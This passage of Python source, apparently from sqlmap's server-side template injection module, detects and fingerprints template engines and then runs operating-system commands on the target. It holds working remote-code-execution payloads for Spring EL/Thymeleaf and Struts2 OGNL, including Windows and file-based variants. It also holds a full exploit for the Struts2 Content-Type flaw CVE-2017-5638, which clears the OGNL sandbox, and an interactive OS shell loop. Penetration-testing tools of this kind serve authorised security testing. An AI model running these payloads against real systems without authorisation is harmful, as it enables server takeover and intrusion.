        if backend and not _backendFromError(_send(place, parameter, _originalValue(place, parameter), errorBody=True)):
            logger.info("%s parameter '%s' triggers a template parser error (%s), but SSTI could not be "
                        "confirmed (no expression evaluation)" % (place, parameter, backend))
            break

    return None, None


def _breakOut(place, parameter):
    """Looks for a value being a part of an already existing expression (e.g. {{ "Hello " + "VALUE" }}). It has to be
    closed first, and all of the other probes and payloads can be used right after"""

    key = (place, parameter)
    a, b = randomInt(3), randomInt(3)
    tested = set()

    for engine in _ENGINE_TABLE:
        if not engine.arithmeticFmt or engine.delimiter in tested:
            continue
        tested.add(engine.delimiter)

        for quote in ('"', "'", ""):
            prefix = "%s%s" % (quote, engine.delimiterClose)
            page = _send(place, parameter, _plainValue(place, parameter) + prefix + _arithmeticPayload(engine.arithmeticFmt, a, b))
            if str(a * b) in _degroup(page or ""):
                _breakouts[key] = prefix
                retVal, evidence = _fingerprint(place, parameter)
                if retVal:
                    return retVal, evidence
                del _breakouts[key]

    return None, None


def sstiScan():
    debugMsg = "'--ssti' is self-contained: it detects SSTI and fingerprints "
    debugMsg += "common template engines when possible. SQL enumeration "
    debugMsg += "switches (--banner, --dbs, --tables, --users, --sql-query) are ignored"
    logger.debug(debugMsg)

    # CVE-2017-5638 (S2-045): OGNL via the Content-Type header - a distinct, non-reflected Struts2
    # vector that needs no request parameter, so it is probed once up front. Reporting it must NOT
    # short-circuit the rest of the scan: request PARAMETERS can be independently SSTI-injectable and
    # were previously never tested once this fired.
    struts2 = _probeStruts2Header(conf.url)
    if struts2:
        logger.info("%s header is vulnerable to SSTI (back-end: 'Struts2 (OGNL)', CVE-2017-5638)" % HTTP_HEADER.CONTENT_TYPE)
        if conf.beep:
            beep()
        reportFinding(HTTP_HEADER.CONTENT_TYPE, PLACE.CUSTOM_HEADER, "SSTI", "Struts2 OGNL injection via Content-Type header (CVE-2017-5638)", "%{(#_memberAccess=...).(...)}", "Struts2 (OGNL)")
        storeAbility("os")
        if not any(conf.get(_) for _ in ("osCmd", "osShell")):
            logger.info("the back-end 'Struts2 (OGNL)' allows OS command execution via this injection. "
                        "You are advised to try switch '--os-shell' (interactive) or option '--os-cmd' (single command)")
        if conf.get("osCmd"):
            _dumpS2045(conf.url, conf.osCmd)
        if conf.get("osShell"):
            _osShell(lambda cmd: _dumpS2045(conf.url, cmd))

    if not conf.paramDict:
        if not struts2:
            logger.error("no parameter(s) found for testing (e.g. provide GET parameters or option '--data')")
        else:
            logger.info("SSTI scan complete")
        return

    tested = 0
    found = []

    for place in (_ for _ in SSTI_PLACES if _ in conf.paramDict):
        # mirror sqlmap's SQL place level-gating: Cookie parameters are only tested at --level >= 2
        if place == PLACE.COOKIE and conf.level < 2:
            continue
        for parameter in list(conf.paramDict[place].keys()):
            if skipParameter(place, parameter):
                continue

            tested += 1
            logger.info("testing SSTI on %s parameter '%s'" % (place, parameter))

            _breakouts.pop((place, parameter), None)
            engine, evidence = _fingerprint(place, parameter)
            if not engine:
                engine, evidence = _breakOut(place, parameter)
            if engine:
                found.append((place, parameter, engine, evidence))
                logger.info("%s parameter '%s' is vulnerable to SSTI (back-end: '%s')" % (place, parameter, engine.name))
                if conf.beep:
                    beep()

                # report the payload that ACTUALLY proved the finding, not merely one the engine
                # supports - showing the 7*7 arithmetic payload when only the boolean oracle fired
                # misrepresents what was tested
                if evidence.get("arithmetic") and engine.arithmeticFmt:
                    payload = _originalValue(place, parameter) + _arithmeticPayload(engine.arithmeticFmt, 7, 7)
                else:
                    payload = _originalValue(place, parameter) + engine.booleanTrue
                title = "SSTI %s injection" % engine.name
                reportFinding(parameter, place, "SSTI", title, payload, engine.name)

                if evidence.get("arithmetic"):
                    logger.info("template expression evaluation confirmed (arithmetic)")
                if evidence.get("boolean"):
                    logger.info("boolean-based inference confirmed")

    if not found:
        if tested:
            warnMsg = "no parameter appears to be injectable via SSTI (%d tested)" % tested
        else:
            warnMsg = "no parameters found to test for SSTI"
        logger.warning(warnMsg)
    else:
        engines = set(engine.name for _, _, engine, _ in found)
        if len(engines) == 1:
            logger.info("back-end template engine: '%s'" % engines.pop())
        else:
            logger.info("back-end template engines: %s" % ", ".join(sorted(engines)))

    if found:
        wantsTakeover = any(conf.get(_) for _ in ("osCmd", "osShell"))

        # Rank ALL confirmed vectors, not just found[0]: automatic exploitation must select the
        # strongest VERIFIED takeover vector - the first confirmed slot may not support command
        # execution while a later one does. Candidates are the exact-engine, proof-backed slots; the
        # winner is the first whose reflection-proof RCE capability actually confirms.
        candidates = [(pl, pr, en, ev) for (pl, pr, en, ev) in found if _canTakeover(en, ev)]
        rceSlot = None
        for pl, pr, en, ev in candidates:
            if _probeRce(pl, pr, en):
                rceSlot = (pl, pr, en, ev)
                storeAbility("os")
                break

        # `--ssti` is an auxiliary, self-contained switch, so once SSTI is confirmed we AUTOMATICALLY
        # probe whether OS command execution is reachable and advise the takeover switches. Users of
        # this niche switch generally don't know to try --os-shell/--os-cmd (actual execution still
        # requires those switches).
        if not wantsTakeover:
            if rceSlot:
                _, _, en, _ = rceSlot
                logger.info("the back-end '%s' allows OS command execution via %s parameter '%s'. You "
                            "are advised to try switch '--os-shell' (interactive) or option '--os-cmd' "
                            "(single command)" % (en.name, rceSlot[0], rceSlot[1]))
        # --os-cmd / --os-shell: RCE via SSTI (reuses existing SQL takeover flags)
        elif not candidates:
            logger.error("OS takeover requires an exact template engine fingerprint and a confirmed expression evaluation "
                         "(arithmetic or boolean-based), which none of the vulnerable parameters provide")
        else:
            # prefer the capability-verified vector; fall back to the first takeover-capable candidate
            # (the user explicitly asked, and _executeCommand carries its own capture fallbacks)
            pl, pr, en, ev = rceSlot or candidates[0]
            if conf.get("osCmd"):
                _executeCommand(pl, pr, en, conf.osCmd, rceSlot is not None)

            # Interactive shell runs even under --batch (mirrors the SQL --os-shell, which reads
            # commands straight from the terminal); EOF / 'exit' / 'quit' leaves it.
            if conf.get("osShell"):
                _osShell(lambda cmd: _executeCommand(pl, pr, en, cmd, rceSlot is not None))

    logger.info("SSTI scan complete")


def _escapeSingleQuoted(value):
    """Escape backslashes and single quotes for embedding in a single-quoted string."""
    return value.replace("\\", "\\\\").replace("'", "\\'")


def _canTakeover(engine, evidence):
    """Require exact engine fingerprint (not a family guess) and confirmed
    proof before attempting OS command execution."""
    if not engine.rcePayloads:
        return False
    if "(probable" in engine.name or "-like" in engine.name:
        return False
    if not (evidence.get("arithmetic") or evidence.get("boolean")):
        return False
    return True


# Modern JDKs reflectively block Process.getInputStream()/waitFor() (the package-private
# java.lang.ProcessImpl), so the in-band stdout-capture RCE payloads silently return NO output on any
# recent JVM - the common real-world case. Two-step fallback, keyed by exact engine name: run the
# command redirecting stdout+stderr to a temp file (blind exec; ProcessBuilder is public), then read
# that file back via the public java.nio.file.Files API. {CMD} = shell-quoted command, {OUTFILE} = temp path.
_FILE_RCE = {
    "Spring EL / Thymeleaf": (
        "${new ProcessBuilder(new String[]{'/bin/sh','-c','{CMD} > {OUTFILE}'}).start()}",
        "${new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('{OUTFILE}')))}",
    ),
    "Struts2 (OGNL)": (
        "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'/bin/sh','-c','{CMD} > {OUTFILE} 2>&1'})).(#p.start())}",
        "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(new java.lang.String(@java.nio.file.Files@readAllBytes(new java.io.File('{OUTFILE}').toPath())))}",
    ),
}

# Windows variants of the Java file-based channel: exec via cmd.exe (/bin/sh does not exist), read back
# the same way. Selected by _fileRceCapture when the Unix family did not confirm execution.
_FILE_RCE_WINDOWS = {
    "Spring EL / Thymeleaf": (
        "${new ProcessBuilder(new String[]{'cmd.exe','/c','{CMD} > {OUTFILE} 2>&1'}).start()}",
        "${new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get('{OUTFILE}')))}",
    ),
    "Struts2 (OGNL)": (
        "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'cmd.exe','/c','{CMD} > {OUTFILE} 2>&1'})).(#p.start())}",
        "%{(#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(new java.lang.String(@java.nio.file.Files@readAllBytes(new java.io.File('{OUTFILE}').toPath())))}",
    ),
}


# --- OS/shell-family RCE command builders -----------------------------------
# Reflection-proof primitives per family; `_probeRce`/`_executeCommand` try each family (Unix first) so
# takeover works on a Windows-hosted template engine without a separate OS-detection round-trip.
#   challenge(a, b)            -> a command whose STDOUT is the derived product a*b (never in the request)
#   framed(cmd, sa, sb, ea, eb) -> a command printing <sa><sb><cmd-stdout><ea><eb>, the markers built by
#                              RUNTIME concatenation so the completed marker never appears in the request
def _unixChallenge(a, b):
    return "echo $((%d*%d))" % (a, b)


def _winChallenge(a, b):
    # `set /a` evaluates integer arithmetic and prints the result; cmd /c so it runs even when the engine
    # execs a binary directly (Runtime.exec) rather than through a shell
    return "cmd /c set /a %d*%d" % (a, b)


def _unixFramed(cmd, sa, sb, ea, eb):
    # printf concatenates its two %s (sa+sb / ea+eb) at runtime; the request carries them separated
    # Note: a '<' canary is printed right after the start marker - it reveals whether the engine HTML-escapes the output
    return "printf %%s%%s %s %s; printf %%s \\<; %s; printf %%s%%s %s %s" % (sa, sb, cmd, ea, eb)


def _winFramed(cmd, sa, sb, ea, eb):
    # `echo|set /p=X` prints X with NO trailing newline; `&` sequences the commands, so stdout is the
    # runtime concatenation <sa><sb><cmd-stdout><ea><eb> - the joined markers are absent from the request
    return 'cmd /c "echo|set /p=%s&echo|set /p=%s&%s&echo|set /p=%s&echo|set /p=%s"' % (sa, sb, cmd, ea, eb)


_SHELL_FAMILIES = (
    ("unix", _unixChallenge, _unixFramed),
    ("windows", _winChallenge, _winFramed),
)

# per-family temp file + cleanup for the Java file-based channel
_FILE_TEMP = {
    "unix": (lambda name: "/tmp/%s" % name, _FILE_RCE, lambda f: "rm -f %s" % f),
    "windows": (lambda name: "%%TEMP%%\\%s" % name, _FILE_RCE_WINDOWS, lambda f: "cmd /c del /q %s" % f),
}


def _commandOutput(page, baseline, original, payload, engine):
    """Extract genuine command output from a response via baseline diff, rejecting error pages and
    reflected-payload fragments. Returns the cleaned output string, or None when there is none."""
    if not page:
        return None
    if engine.errorRegex and _isError(page, engine):
        return None

    text = getUnicode(page)
    baseText = getUnicode(baseline or "")
    output = ""

    if baseText and text != baseText:
        sm = difflib.SequenceMatcher(None, baseText, text)
        parts = [text[j1:j2] for tag, i1, i2, j1, j2 in sm.get_opcodes() if tag in ("insert", "replace")]
        if parts:
            output = "".join(parts).strip()

    if not output:
        output = text
        if original and output.startswith(original):
            output = output[len(original):]
        output = output.strip()

    # A template that ECHOED our payload directive instead of executing it is reflection, not output.
    # The test is whether the injected DIRECTIVE leaked into the response (payload fragment present in
    # output), NOT whether the output happens to be a substring of the payload - the latter discarded
    # legitimate results such as `echo hello` -> "hello" (naturally a substring of "...echo hello...").
    if output and payload and (payload in output or _ratio(output, payload) >= UPPER_RATIO_BOUND):
        return None

    # A bare Process-object toString ("Process[pid=..]" on JDK9+, "java.lang.UNIXProcess@.."/"ProcessImpl@.."
    # on JDK8) means the command RAN but its stdout was never captured (a blind exec) - not real output,
    # so reject it and let the caller fall through to the file-based capture (_FILE_RCE).
    if output and re.search(r"Process\[pid=|(?:UNIXProcess|ProcessImpl|Process)@[0-9a-f]", output):
        return None

    if output and _ratio(output, baseText) < UPPER_RATIO_BOUND:
        if output != baseText.strip() and not (baseText and baseText.replace(original, "").strip() == output):
            return output

    return None


def _fileRceCapture(place, parameter, engine, original, cmd, extract):
    """Two-step file-based RCE for JDK-hardened Java engines (see _FILE_RCE): fire the exec payload
    (redirects the command's output to a random temp file), then poll-read that file. Tries the Unix
    family (/tmp, /bin/sh) then the Windows family (%TEMP%, cmd.exe). 'extract' is a callback
    (readPayload, page) -> result-or-None. The temp-file write is async of the blind start(), so the read
    is retried a few times. Returns whatever 'extract' yields, else None."""
    for family, (tempPath, specs, cleanupCmd) in _FILE_TEMP.items():
        spec = specs.get(engine.name)
        if not spec:
            continue

        execTemplate, readTemplate = spec
        outFile = tempPath(randomStr(length=12, lowercase=True))
        execPayload = execTemplate.replace("{CMD}", _escapeSingleQuoted(cmd)).replace("{OUTFILE}", outFile)
        _send(place, parameter, original + execPayload)   # launches the process; its (error) response is ignored

        readPayload = readTemplate.replace("{OUTFILE}", outFile)
        result = None
        for _ in range(3):
            page = _send(place, parameter, original + readPayload)
            result = extract(readPayload, page)
            if result is not None:
                break
            time.sleep(1)

        # best-effort cleanup: don't leave the random temp file behind on the target
        try:
            cleanup = execTemplate.replace("{CMD}", _escapeSingleQuoted(cleanupCmd(outFile))).replace("{OUTFILE}", outFile)
            _send(place, parameter, original + cleanup)
        except Exception:
            pass
        if result is not None:
            return result
    return None


def _derivedExecuted(page, baseline, expected):
    """Reflection-proof proof-of-execution test using a DERIVED challenge. The probe runs `echo
    $((A*B))`: only A and B appear in the request, never their product. A template/app that merely
    REFLECTS the request - raw, URL-encoded, HTML-escaped, or otherwise transformed - therefore CANNOT
    reproduce the product, because it is not present anywhere in the payload. So the product appearing
    in the response, and being absent from the untouched baseline, is genuine command output. Returns
    True or None (None keeps the _fileRceCapture callback contract)."""
    if not page or (baseline and expected in baseline):
        return None
    return True if expected in page else None


def _probeRce(place, parameter, engine):
    """Quiet RCE-capability check: run a DERIVED arithmetic challenge (`echo $((A*B))`) via the engine's
    RCE payloads and confirm OS command execution is reachable. Used to advise the user once SSTI is
    confirmed. The expected result (the product) is NOT present in the request, so no reflection -
    encoded or not - can fake it (see _derivedExecuted); two independently-randomized confirmations are
    required. In-band capture is tried first; if blocked (e.g. a hardened JDK whose stdout capture is
    reflectively disabled) it confirms via the two-step file-based channel (inherently reflection-proof
    - the value comes from shell evaluation into a file we wrote - and self-cleans)."""

    if not engine.rcePayloads:
        return False

    original = _originalValue(place, parameter) or ""
    baseline = getUnicode(_send(place, parameter, original) or "")

    # COUNT confirmations, not loop iterations: a challenge whose product coincidentally collides with
    # the baseline is skipped and REGENERATED (it does not count as a confirmation), so an all-collision
    # run can never fall through the loop and return success with zero executed payloads.
    confirmed = generated = 0
    while confirmed < 2 and generated < 10:
        generated += 1
        a, b = randomInt(4), randomInt(4)
        expected = str(a * b)
        if expected in baseline or expected in (str(a) + str(b)):   # coincidental collision -> regenerate
            continue

        hit = False
        # try each OS/shell family's derived challenge (Unix first, then Windows `set /a`)
        for _family, challenge, _framed in _SHELL_FAMILIES:
            cmd = challenge(a, b)
            for payloadTemplate, _description in engine.rcePayloads:
                payload = payloadTemplate.replace("{CMD}", cmd)
                page = getUnicode(_send(place, parameter, original + payload) or "")
                if _derivedExecuted(page, baseline, expected):
                    hit = True
                    break
            if hit:
                break

        if not hit:
            # in-band capture blocked -> confirm via the two-step file-based channel (self-cleaning);
            # a Unix-family challenge is fine here (the file channel picks the OS family itself)
            hit = bool(_fileRceCapture(place, parameter, engine, original, _unixChallenge(a, b),
                                       lambda readPayload, page: _derivedExecuted(getUnicode(page or ""), baseline, expected)))
        if not hit:
            return False
        confirmed += 1

    return confirmed >= 2


def _framedOutput(page, start, end):
    """Slice a command's real stdout from a response that bracketed it between two DERIVED markers. Each
    marker is the concatenation of two random fragments that the shell joins at runtime (`printf %s%s A
    B` -> `AB`); the completed marker `AB` never appears literally in the request (which carries `A B`
    separated), so a reflected payload - raw, URL-encoded, HTML-escaped, whitespace/case-normalized -
    cannot reproduce it. Finding both markers in order therefore proves execution, and the text between
    them is genuine output. Returns the sliced text or None."""
    if not page or start not in page:
        return None
    i = page.index(start) + len(start)
    j = page.find(end, i)
    if j < 0:
        return None
    return page[i:j].strip()


def _executeCommand(place, parameter, engine, cmd, confirmed=False):
    """Execute an OS command via the engine's RCE payloads. Preferred capture brackets the command's
    output between two random markers so it slices out cleanly - immune to dynamic page material and to
    reflection. Falls back to a baseline diff for engines whose RCE payload does not run through a shell
    (no ';' sequencing), then to a two-step file-based capture for JDK-hardened Java engines whose in-band
    stdout is reflectively blocked (see _FILE_RCE)."""

    safeCmd = _escapeSingleQuoted(cmd)
    original = _originalValue(place, parameter) or ""
    baseline = _send(place, parameter, original)

    # (1) reflection-proof boundary-marker capture. Each marker is a RUNTIME concatenation of two
    # fragments (`printf %s%s A B` -> `AB` on Unix; `echo|set /p=A&echo|set /p=B` -> `AB` on Windows),
    # so the completed marker `AB` is never literally in the request - encoded/escaped reflection cannot
    # forge it. Both OS families are tried (Unix first); the one whose shell actually runs wins.
    for _family, _challenge, framed in _SHELL_FAMILIES:
        sa, sb, ea, eb = (randomStr(6, lowercase=True) for _ in range(4))
        start, end = sa + sb, ea + eb
        framedCmd = _escapeSingleQuoted(framed(cmd, sa, sb, ea, eb))
        for payloadTemplate, description in engine.rcePayloads:
            payload = payloadTemplate.replace("{CMD}", framedCmd)

            # Note: raw page (i.e. without sqlmap's generic decoding, which would e.g. turn a genuine '%41' into 'A')
            disableHtmlDecoding = kb.disableHtmlDecoding
            kb.disableHtmlDecoding = _family == "unix"
            try:
                page = getUnicode(_send(place, parameter, original + payload) or "")
            finally:
                kb.disableHtmlDecoding = disableHtmlDecoding

            out = _framedOutput(page, start, end)
            # Note: without a shell (e.g. Java's Runtime.exec) printf recycles its format over the rest of the (unexecuted) command
            # line (e.g. ';id;printf%s%s'), "reproducing" both markers by itself - leftover format is the telltale
            if out is not None and "%s%s" not in out:
                if _family == "unix":
                    if out.startswith("&lt;"):      # engine HTML-escaped the output (e.g. Jinja2 with autoescaping)
                        out = htmlUnescape(out[len("&lt;"):]).strip()
                    elif out.startswith("<"):       # raw output
                        out = out[len("<"):].strip()
                reportText("\nos-shell (%s) [%s]:\n" % (cmd, description), cmd, out, "command")
                return

    # (2) file-based capture (JDK-hardened Java engines) - reflection-proof (reads a file we wrote)
    output = _fileRceCapture(place, parameter, engine, original, cmd,
                             lambda readPayload, page: _commandOutput(page, baseline, original, readPayload, engine))
    if output is not None:
        reportText("\nos-shell (%s) [file-based]:\n" % cmd, cmd, output, "command")
        return

    # (3) LAST resort: unframed payload + baseline diff. This channel is NOT reflection-proof - a
    # baseline difference can be dynamic page material (a rotating CSRF token, timestamp, ad, request
    # id) or an evaluated payload (e.g. `id` is just a text in JavaScript), so its output is shown only with
    # an explicit UNVERIFIED caveat, never as clean stdout. Command was run only if _probeRce() has proven it.
    for payloadTemplate, description in engine.rcePayloads:
        payload = payloadTemplate.replace("{CMD}", safeCmd)
        page = _send(place, parameter, original + payload)
        output = _commandOutput(page, baseline, original, payload, engine)
        if output is not None:
            if confirmed:
                logger.warning("command execution confirmed, but its output could not be reliably "
                               "retrieved (text below might contain unrelated page content)")
            else:
                logger.warning("command execution could not be confirmed (text below might be just a part of the page)")
            reportText("\nos-shell (%s) [%s, UNVERIFIED diff]:\n" % (cmd, description), cmd, output, "command", "The command was run, but this could be just a part of the page" if confirmed else "It is not certain that the command was run, as this could be just a part of the page")
            return

    logger.warning("no output received for OS command '%s'" % cmd)


def _osShell(execFn):
    """Shared interactive OS-shell loop (runs under --batch like the SQL one). execFn(cmd) runs and
    reports a single command. EOF / 'exit' / 'quit' leaves."""
    from lib.core.common import readInput
    logger.info("calling SSTI OS shell. Enter commands or 'exit'/'quit' to leave")
    while True:
        cmd = readInput("os-shell> ", checkBatch=False)
        if not cmd or cmd.strip().lower() in ("exit", "quit"):
            break
        execFn(cmd.strip())


# CVE-2017-5638 (S2-045): OGNL injection via the Content-Type header of a Jakarta-multipart Struts2
# action - a distinct vector from the parameter one: the Content-Type is NOT reflected, so the payload
# writes its result straight to the HTTP response. The prefix resets OGNL member access and clears the
# excluded classes/packages (the modern-Struts2 sandbox); {ACTION} prints a marker (detection) or runs
# a command and copies its stdout to the response (exploitation).
_S2045_TEMPLATE = ("%{(#nike='multipart/form-data')."
    "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
    "(#_memberAccess?(#_memberAccess=#dm):"
    "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
    "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
    "(#ognlUtil.getExcludedPackageNames().clear())."
    "(#ognlUtil.getExcludedClasses().clear())."
    "(#context.setMemberAccess(#dm))))."
    "(#resp=@org.apache.struts2.ServletActionContext@getResponse())."
    "{ACTION}}")


def _s2045Send(url, action):
    """Send one request carrying the S2-045 Content-Type payload ({ACTION} substituted in)."""
    payload = _S2045_TEMPLATE.replace("{ACTION}", action)
    try:
        page, _, _ = Request.getPage(url=url, auxHeaders={HTTP_HEADER.CONTENT_TYPE: payload},
                                     raise404=False, silent=True)
        return getUnicode(page or "")
    except Exception as ex:
        logger.debug("S2-045 Content-Type probe failed: %s" % getUnicode(ex))
        return ""


def _probeStruts2Header(url):
    """Detect CVE-2017-5638 with a reflection-PROOF derived challenge. Rather than printing a literal
    marker (which a server that merely reflects the Content-Type header would echo back -> false
    positive), have OGNL COMPUTE an arithmetic product and print it: only the operands A and B appear in
    the header, never the product, so no header reflection - raw, HTML-escaped or URL-encoded - can
    reproduce it. Requires TWO independently-randomized confirmations against a baseline. Returns True on
    confirmed execution, else None."""
    baseline = _s2045Send(url, "(#resp.getWriter().flush())")      # benign no-op baseline (no marker)
    # COUNT confirmations, not iterations: a product colliding with the baseline is regenerated, so an
    # all-collision run can never return success without an actually-evaluated challenge.
    confirmed = generated = 0
    while confirmed < 2 and generated < 10:
        generated += 1
        a, b = randomInt(4), randomInt(4)
        expected = str(a * b)
        if expected in (baseline or "") or expected in (str(a) + str(b)):
            continue                                                # coincidental collision -> regenerate
        action = "(#w=#resp.getWriter()).(#w.print(%d*%d)).(#w.flush())" % (a, b)
        page = _s2045Send(url, action)
        if not (page and expected in page and expected not in (baseline or "")):
            return None
        confirmed += 1
    return True if confirmed >= 2 else None


def _executeStruts2Header(url, cmd):
    """Run an OS command through the S2-045 Content-Type vector and return its stdout. The output is
    bracketed by DERIVED markers - each is two random fragments the shell concatenates at runtime
    (`printf %s%s A B` -> `AB`), so the completed marker never appears literally in the header and a
    reflected header cannot forge it (nor be sliced as fake 'output')."""
    sa, sb, ea, eb = (randomStr(6, lowercase=True) for _ in range(4))
    start, end = sa + sb, ea + eb
    wrapped = "printf %%s%%s %s %s; %s 2>&1; printf %%s%%s %s %s" % (sa, sb, cmd, ea, eb)
    action = ("(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'/bin/sh','-c','%s'}))."
              "(#p.redirectErrorStream(true)).(#pr=#p.start())."
              "(@org.apache.commons.io.IOUtils@copy(#pr.getInputStream(),#resp.getOutputStream()))."
              "(#resp.getOutputStream().flush())") % _escapeSingleQuoted(wrapped)
    page = _s2045Send(url, action)
    if start in page and end in page and page.index(start) < page.index(end):
        return page.split(start, 1)[-1].split(end, 1)[0].strip("\r\n")
    return None


def _dumpS2045(url, cmd):
    """Run one command via the S2-045 vector and report its output (or a no-output warning)."""
    output = _executeStruts2Header(url, cmd)
    if output is not None:
        reportText("\nos-shell (%s) [S2-045 Content-Type]:\n" % cmd, cmd, output, "command")
    else:
        logger.warning("no output received for OS command '%s'" % cmd)
